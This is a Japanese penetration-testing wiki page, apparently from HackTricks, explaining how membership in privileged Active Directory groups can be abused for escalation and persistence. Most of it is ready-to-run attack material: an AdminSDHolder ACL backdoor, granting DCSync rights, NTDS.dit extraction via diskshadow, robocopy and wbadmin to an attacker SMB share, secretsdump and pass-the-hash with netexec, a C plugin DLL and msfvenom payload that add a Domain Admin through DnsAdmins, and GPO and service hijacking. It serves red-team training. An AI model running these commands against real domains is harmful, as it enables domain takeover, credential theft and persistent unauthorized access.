# <span class="translation-source-anchor" id="privileged-groups"></span>特権グループ

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>管理者権限を持つ既知のグループ

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

このグループには、ドメイン上で管理者権限を持たないアカウントとグループを作成する権限があります。また、Domain Controller（DC）へのローカルログインも許可されます。

このグループのメンバーを確認するには、次のコマンドを実行します。

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

新しいユーザーの追加と、DC へのローカルログインが許可されています。<sup>[[1]](#references)</sup>

アカウント管理の権限からローカル管理者権限へ至る条件付きの経路として、**コンピューターの LAPS パスワードを読み取る権限を委任された通常のグループ**があります。そのグループに対して実際に有効なメンバーシップ変更権限があるか、そのグループが保護対象か、新規作成したアカウントまたは制御下にあるアカウントが実際に加入できるかを確認してください。対象コンピューターの LAPS 読み取り権限をテストする前に、アカウントのトークンを更新してください。暗号化された Windows LAPS では、ディレクトリの読み取り権限とパスワードの復号権限は別々に必要です。グループのメンバーシップや Account Operators のメンバーシップだけでは、どちらの権限もあることの証明にはなりません。[Microsoft による Account Operators の権限範囲の説明](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups)と[Windows LAPS の権限委任](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)を参照してください。

## <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder グループ

**AdminSDHolder** グループのアクセス制御リスト（ACL）は、高い権限を持つグループを含む、Active Directory 内のすべての「保護対象グループ」の権限を設定するため、重要です。この仕組みは、不正な変更を防ぐことで、これらのグループのセキュリティを確保します。

攻撃者は、**AdminSDHolder** グループの ACL を変更し、標準ユーザーにすべての権限を付与することで、この仕組みを悪用できます。これにより、そのユーザーはすべての保護対象グループを完全に制御できるようになります。そのユーザーの権限が変更または削除されても、システムの設計上、1 時間以内に自動的に復元されます。<sup>[[14]](#references)</sup>

最近の Windows Server のドキュメントでも、複数の組み込みオペレーターグループ（`Account Operators`、`Backup Operators`、`Print Operators`、`Server Operators`、`Domain Admins`、`Enterprise Admins`、`Key Admins`、`Enterprise Key Admins` など）は **保護対象** オブジェクトとして扱われています。**SDProp** プロセスは、デフォルトでは **PDC Emulator** 上で 60 分ごとに実行され、保護対象オブジェクトに `adminCount=1` を設定し、継承を無効にします。これは永続化だけでなく、保護対象グループから削除された後も継承しない ACL が残っている、かつての特権ユーザーを探す際にも役立ちます。<sup>[[12]](#references)</sup>

メンバーの確認と権限の変更に使用するコマンドは次のとおりです。

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

復元処理を迅速に行うためのスクリプトが用意されています：[Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1)。

詳細については、[ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)を参照してください。<sup>[[14]](#references)</sup>

## AD Recycle Bin

削除されたオブジェクトを表示できるかどうかは、有効なディレクトリ権限によって決まります。グループ名だけでは、現在のIDがオブジェクトを一覧表示または復元できることの証明にはなりません。完全な復元を行うには、削除前にAD Recycle Binが有効になっている必要があります。また、復元には、命名コンテキストのルートに対するReanimate-Tombstones、名前変更権限、および復元先コンテナーに対するCREATE_CHILDも必要です。[MicrosoftのRecycle Binガイダンス](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin)と[削除取り消しの認可規則](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)では、これらの条件が区別されています。削除されたオブジェクトの読み取り権限を持つ、認可されたIDは、機密情報が明らかになる可能性のあるレコードを調査できます：

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

これは **過去に存在した権限取得経路の復元** に役立ちます。削除されたオブジェクトからも、`lastKnownParent`、`memberOf`、`sIDHistory`、`adminCount`、古い SPN、または別のオペレーターが後で復元できる、削除された特権グループの DN が分かる場合があります。

アプリケーション定義の属性にも、オブジェクトが削除済みの状態にある間、古い認証情報が残っている場合があります。これは独立した調査の手がかりとして扱ってください。現在の ID に、削除されたオブジェクトを列挙する権限 **および** その属性を読み取る権限が必要であり、その値は使用可能な認証情報で、なお有効なプリンシパルがそれを受け付ける必要があります。グループメンバーシップや削除されたアカウント名だけでは、これらのどの条件も満たしていると証明できません。通常の列挙中に認証情報の値を表示しないでください。[Microsoft の Recycle Bin に関するドキュメント](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) には、削除後の属性の保持について記載されています。

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>委任された ACL を通じた削除済みアカウントの復元

ACL ツールが削除済みアカウントに対して示す `WRITE` という結果は手がかりであり、復元に必要なすべての権限が有効である証拠ではありません。<sup>[[18]](#references)</sup> 削除済みオブジェクトの ACL と `lastKnownParent` を直接確認してください。BloodHound のパスには、削除済みオブジェクトの ACL が含まれない場合があります。<sup>[[19]](#references)</sup> 復元されたアカウントにはパスワードハッシュが保持されている場合がありますが、復元によってパスワードが開示されたり、パスワードをリセットする権限が付与されたりするわけではありません。認証には、引き続き有効な認証情報が必要です。<sup>[[19]](#references)</sup>

非表示の削除済みアカウントを列挙し、Linux から復元権限を確認するには、リサイクル済みオブジェクトと無効化されたリンクに対応する LDAP コントロールを指定して `bloodyAD` を使用します。次に、選択したアカウントを `sAMAccountName` で復元します。例に示すドメイン、ホスト、ID は評価対象の環境に合わせて置き換え、書き込み前に対象の DN と `lastKnownParent` を確認してください。<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>ドメインコントローラーへのアクセス

ユーザーが `Server Operators` グループに所属していない限り、DC 上のファイルへのアクセスは制限されます。このグループへの所属によって、アクセス権のレベルが変わります。

### <span class="translation-source-anchor" id="privilege-escalation"></span>権限昇格

Sysinternals の `PsService` または `sc` を使用すると、サービスのアクセス許可を確認・変更できます。たとえば、`Server Operators` グループは特定のサービスを完全に制御できるため、任意のコマンドを実行して権限を昇格できます。<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

このコマンドにより、`Server Operators` がフルアクセス権を持ち、権限昇格のためにサービスを操作できることが分かります。

## Backup Operators

`Backup Operators` のメンバーシップにより、ホストのローカルポリシーとログオンセッションによっては、`SeBackupPrivilege` と `SeRestorePrivilege` が付与される場合があります。`whoami /groups` と `whoami /priv` を使い、**コマンドを実行しているプロセスの有効なトークン**を確認してください。メンバーであることだけでは、`SeBackupPrivilege` が存在し、有効になっているとは証明できません。権限が存在していても無効になっている場合は、そのトークン内で有効化できる可能性があります。権限が存在しないか削除されている場合、これらのバックアップ操作では使用できません。`SeBackupPrivilege` は、バックアップ対応 API（たとえば `FILE_FLAG_BACKUP_SEMANTICS` や `robocopy /B`）を通じた、保護された対象の**読み取り**を可能にします。`SeRestorePrivilege` は復元・書き込み操作のための別の権限です。通常のディレクトリ一覧表示やコピーでは、必ずしもバックアップセマンティクスが使用されるとは限りません。<sup>[[1]](#references)</sup>

グループメンバーを一覧表示するには、次を実行します。

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>ローカル攻撃

有効なトークンに `SeBackupPrivilege` があるホストでは、次のバックアップ機能を利用したコピーにより、保護されたファイルを読み取れます。

1. 必要なライブラリをインポートします:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. 権限が存在するものの無効になっている場合は、それを有効にし、このプロセスでの状態を確認します：

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. アクセスが制限されたディレクトリからファイルをコピーします。たとえば、次のようにします。

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>AD 攻撃

`NTDS.dit` は、**ドメインコントローラー（DC）** 上の Active Directory データベースです。この手順には、対象の DC 上で適切なトークンを持ち、データベースを含むボリュームにアクセスできることが必要です。別の場所で Backup Operators のメンバーであっても、特定の DC へのアクセス権は得られません。稼働中のデータベースは通常ロックされているため、コピーする前に、アクセス可能なシャドウコピーまたは別のバックアップ機能を使用します。シャドウコピーを作成または公開できるかどうかは、ホストの VSS 構成と実行者の権限にも左右されます。以下の例では、DC の `NTDS.dit` が `C:` の `\Windows\NTDS` に保存されていることを前提としています。異なる場合は、ボリュームとパスを調整してください。

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>diskshadow.exe を使用する

1. 許可されている場合は、DC の `C:` ドライブのシャドウコピーを作成し、`F:` として公開します。

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. シャドウコピーから `NTDS.dit` をコピーします。

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

または、ファイルのコピーに `robocopy` を使用します。

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. オフラインで抽出するために、DC の `SYSTEM` ハイブを保存します。`SAM` はメンバーシステム上のローカルアカウントデータベースです。DC の `SAM` ハイブは `NTDS.dit` の代替にはならず、ドメイン Administrator のハッシュの取得元にもなりません：

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. `ntds.dit` と `SYSTEM.SAV` を解析用ホストに転送し、ドメインアカウントのハッシュを抽出します。一方、メンバーシステムから保存した `SAM` ハイブと、それに対応する `SYSTEM` ハイブからは、ローカルアカウントのハッシュが得られます。

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. `NTDS.dit` から **ドメイン** Administrator のハッシュを取得した場合、ドメイン認証に使用できるかテストできます。`SAM.SAV` から取得したローカル Administrator のハッシュは別の認証情報であり、ドメイン Administrator としての認証には使用できません。<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>wbadmin.exe の使用

1. 攻撃者のマシンにある SMB サーバー用に NTFS ファイルシステムを設定し、ターゲットマシンに SMB 認証情報をキャッシュします。
2. `wbadmin.exe` を使用してシステムをバックアップし、`NTDS.dit` を抽出します:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

実践的なデモについては、[IPPSECによるデモ動画](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s)を参照してください。

## DnsAdmins

**DnsAdmins** グループのメンバーは、その権限を悪用して、DNSサーバー上でSYSTEM権限を持つ任意のDLLを読み込ませることができます。DNSサーバーはドメインコントローラー上で稼働していることが多く、この能力は重大な悪用につながる可能性があります。

DnsAdminsグループのメンバーを一覧表示するには、次を使用します。

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>任意の DLL を実行する (CVE‑2021‑40469)

> [!NOTE]
> この脆弱性により、DNS サービス（通常は DC 内）で SYSTEM 権限による任意のコードの実行が可能になります。この問題は 2021 年に修正されました。

メンバーは、次のようなコマンドを使用して、DNS サーバーに任意の DLL（ローカルまたはリモート共有上のもの）を読み込ませることができます。

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

DLL を読み込ませるには、DNS サービスの再起動が必要です（追加の権限が必要になる場合があります）。

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

この攻撃ベクトルの詳細については、ired.teamを参照してください。

#### Mimilib.dll

mimilib.dllを使ってコマンドを実行することも可能です。特定のコマンドやリバースシェルを実行するように変更できます。詳細については、[こちらの記事](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)を参照してください。<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>MitMのためのWPADレコード

DnsAdminsは、グローバルクエリブロックリストを無効にした後でWPADレコードを作成することで、DNSレコードを操作して中間者（MitM）攻撃を実行できます。ResponderやInveighなどのツールを使用して、ネットワークトラフィックのなりすましやキャプチャを行えます。

### Event Log Readers
メンバーはイベントログにアクセスでき、平文のパスワードやコマンド実行の詳細など、機密情報を見つける可能性があります。

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## Exchange Windows Permissions

このグループはドメインオブジェクトの DACL を変更でき、DCSync 権限を付与できる可能性があります。このグループを悪用した権限昇格の手法は、Exchange-AD-Privesc GitHub リポジトリで詳しく説明されています。

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

このグループのメンバーとして操作できる場合、典型的な悪用方法は、攻撃者が制御するプリンシパルに [DCSync](dcsync.md) に必要なレプリケーション権限を付与することです。

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

歴史的に、**PrivExchange** はメールボックスへのアクセス、Exchange 認証の強制、LDAP リレーを連鎖させ、同じ権限を獲得していました。そのリレー経路が緩和されている場合でも、`Exchange Windows Permissions` への直接の所属や Exchange サーバーの制御は、ドメインのレプリケーション権限を得るための価値の高い経路であり続けます。

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Hyper-V 管理者

Hyper-V 管理者は Hyper-V に対する完全なアクセス権を持ちます。この権限を悪用すると、仮想化されたドメインコントローラーを制御できます。これには、稼働中の DC の複製や、NTDS.dit ファイルからの NTLM ハッシュの抽出が含まれます。

### <span class="translation-source-anchor" id="exploitation-example"></span>悪用例

実際の悪用では、従来のホストレベルの LPE 手法よりも、通常は **DC のディスクやチェックポイントへのオフラインアクセス** が使われます。Hyper-V ホストにアクセスできれば、操作者は仮想化されたドメインコントローラーのチェックポイントを作成するかエクスポートし、VHDX をマウントして、ゲスト内の LSASS に触れることなく `NTDS.dit`、`SYSTEM`、その他の機密情報を抽出できます:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

そこから、`Backup Operators` の手順を再利用して、`Windows\NTDS\ntds.dit` とレジストリハイブをオフラインでコピーします。関連するバックアップファイルの手順は次のとおりです。

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

このグループのメンバーは、ドメイン内にグループポリシーを作成できます。ただし、メンバーはグループポリシーをユーザーやグループに適用したり、既存の GPO を編集したりすることはできません。

重要な点は、**作成者が新しい GPO の所有者になる** ことであり、通常はその後、その GPO を編集するのに十分な権限も得られることです。つまり、このグループは、次のいずれかが可能な場合に注目に値します。

- 悪意のある GPO を作成し、管理者を説得してターゲットの OU またはドメインにリンクしてもらう
- 自分が作成し、すでに有用な場所にリンクされている GPO を編集する
- GPO をリンクできる別の委任された権限を悪用し、このグループから編集権限を得る

実際の悪用では、通常、SYSVOL に保存されるポリシーファイルを通じて **Immediate Task**、**スタートアップスクリプト**、**ローカル管理者グループのメンバーシップ**、または **ユーザー権利の割り当て** の変更を追加します。<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

`SYSVOL` を通じて GPO を手動で編集する場合、その変更だけでは不十分です。`versionNumber`、`GPT.ini`、場合によっては `gPCMachineExtensionNames` も更新する必要があります。そうしないと、クライアントはポリシーの更新を無視します。<sup>[[9]](#references)</sup>

## Organization Management

**Microsoft Exchange** が導入されている環境では、**Organization Management** と呼ばれる特別なグループが強力な権限を持ちます。このグループには **ドメイン内の全ユーザーのメールボックスにアクセスする** 権限があり、組織単位（OU）である **「Microsoft Exchange Security Groups」に対する完全な制御権** を持ちます。この制御の対象には **`Exchange Windows Permissions`** グループも含まれ、権限昇格に悪用される可能性があります。

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>権限の悪用とコマンド

#### Print Operators

**Print Operators** グループのメンバーには **`SeLoadDriverPrivilege`** を含む複数の権限が付与されており、これにより **ドメインコントローラーにローカルでログオンする** ことや、ドメインコントローラーのシャットダウン、プリンターの管理が可能です。これらの権限を悪用するには、特に昇格していないコンテキストでは **`SeLoadDriverPrivilege`** が表示されない場合、ユーザーアカウント制御（UAC）を回避する必要があります。<sup>[[1]](#references)</sup>

このグループのメンバーを一覧表示するには、次の PowerShell コマンドを使用します:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

ドメインコントローラーでは、デフォルトの Domain Controller Policy によって `Print Operators` に **`SeLoadDriverPrivilege`** が付与されるため、このグループは危険です。このグループのメンバーの昇格されたトークンを取得できれば、その権限を有効にし、署名済みだが脆弱なドライバーを読み込んで、kernel/SYSTEM の権限を得られます。<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> トークンの扱いについて詳しくは、[アクセストークン](../windows-local-privilege-escalation/access-tokens.md)を参照してください。

#### Remote Desktop Users

このグループのメンバーには、Remote Desktop Protocol (RDP) を介した PC へのアクセスが許可されます。これらのメンバーを列挙するには、次の PowerShell コマンドを使用できます。

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

RDP の悪用に関するさらに詳しい情報は、ペネトレーションテスト専用のリソースにあります。

#### Remote Management Users

メンバーは **Windows Remote Management (WinRM)** を介して PC にアクセスできます。これらのメンバーは、次の方法で列挙できます。

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

**WinRM** に関連する悪用手法については、専用のドキュメントを参照してください。

#### Server Operators

このグループには、バックアップと復元の権限、システム時刻の変更、システムのシャットダウンなど、Domain Controller でさまざまな設定を行う権限があります。<sup>[[1]](#references)</sup> メンバーを列挙するには、次のコマンドを使用します。

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

ドメインコントローラーでは、`Server Operators` は通常、**サービスの設定変更や開始・停止**を行うのに十分な権限を継承し、デフォルトの DC ポリシーを通じて `SeBackupPrivilege`/`SeRestorePrivilege` も付与されます。実際には、これにより **サービス制御の悪用**と **NTDS の抽出**をつなぐ役割を果たします:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

サービスを一覧表示できないからといって、**既知のサービス** へのアクセスがないとは限りません。Service Control Manager は、一覧表示に必要な `SC_MANAGER_ENUMERATE_SERVICE` と `SC_MANAGER_CONNECT` を別々に確認します。名前を指定してサービスを開く際には、`SERVICE_CHANGE_CONFIG` や `SERVICE_START` を含む、そのサービス自体のアクセス権が確認されます。一般的な `sc.exe query` が失敗しても、有効なトークンとそのサービスの ACL を確認してください。構成変更権限があるだけでは、昇格の可能性があるにすぎません。より高い権限への移行が可能かどうかは、サービスの実行アカウント、開始・停止権限、利用可能な起動手段にも左右されます。[Microsoft のサービスアクセス権に関するリファレンス](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)を参照してください。

サービスの ACL によってこのグループに変更・開始権限が与えられている場合は、サービスの実行先を任意のコマンドに変更し、`LocalSystem` として開始した後、元の `binPath` に戻します。サービスの制御が制限されている場合は、上記の `Backup Operators` の手法に切り替えて `NTDS.dit` をコピーします。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ired.team – 特権アカウントとトークン特権](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – 権限昇格のための SeLoadDriverPrivilege の悪用](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – GPO の権限の悪用](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – GPO の悪用、パート 1（Internet Archive）](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver（ntloaddriver.cpp）](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver（eoploaddriver.cpp）](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit（Capcom.sys）](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – レッドチーム担当者のための GPO と OU のガイド](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – ZwLoadDriver 関数](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — 匿名 LDAP → パスワードスプレー → SeBackupPrivilege → ドメイン管理者](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – 付録 C: Active Directory の保護されたアカウントとグループ](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – AdminSDHolder を悪用してバックドアを仕込み、ドメイン管理者権限を永続化する方法](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Active Directory における権限昇格のための DnsAdmins 権限の悪用](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – GenericAll エッジの悪用に関する情報](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – NtLoadDriver 関数（Internet Archive）](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - 削除の取り消しに関する認可規則](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
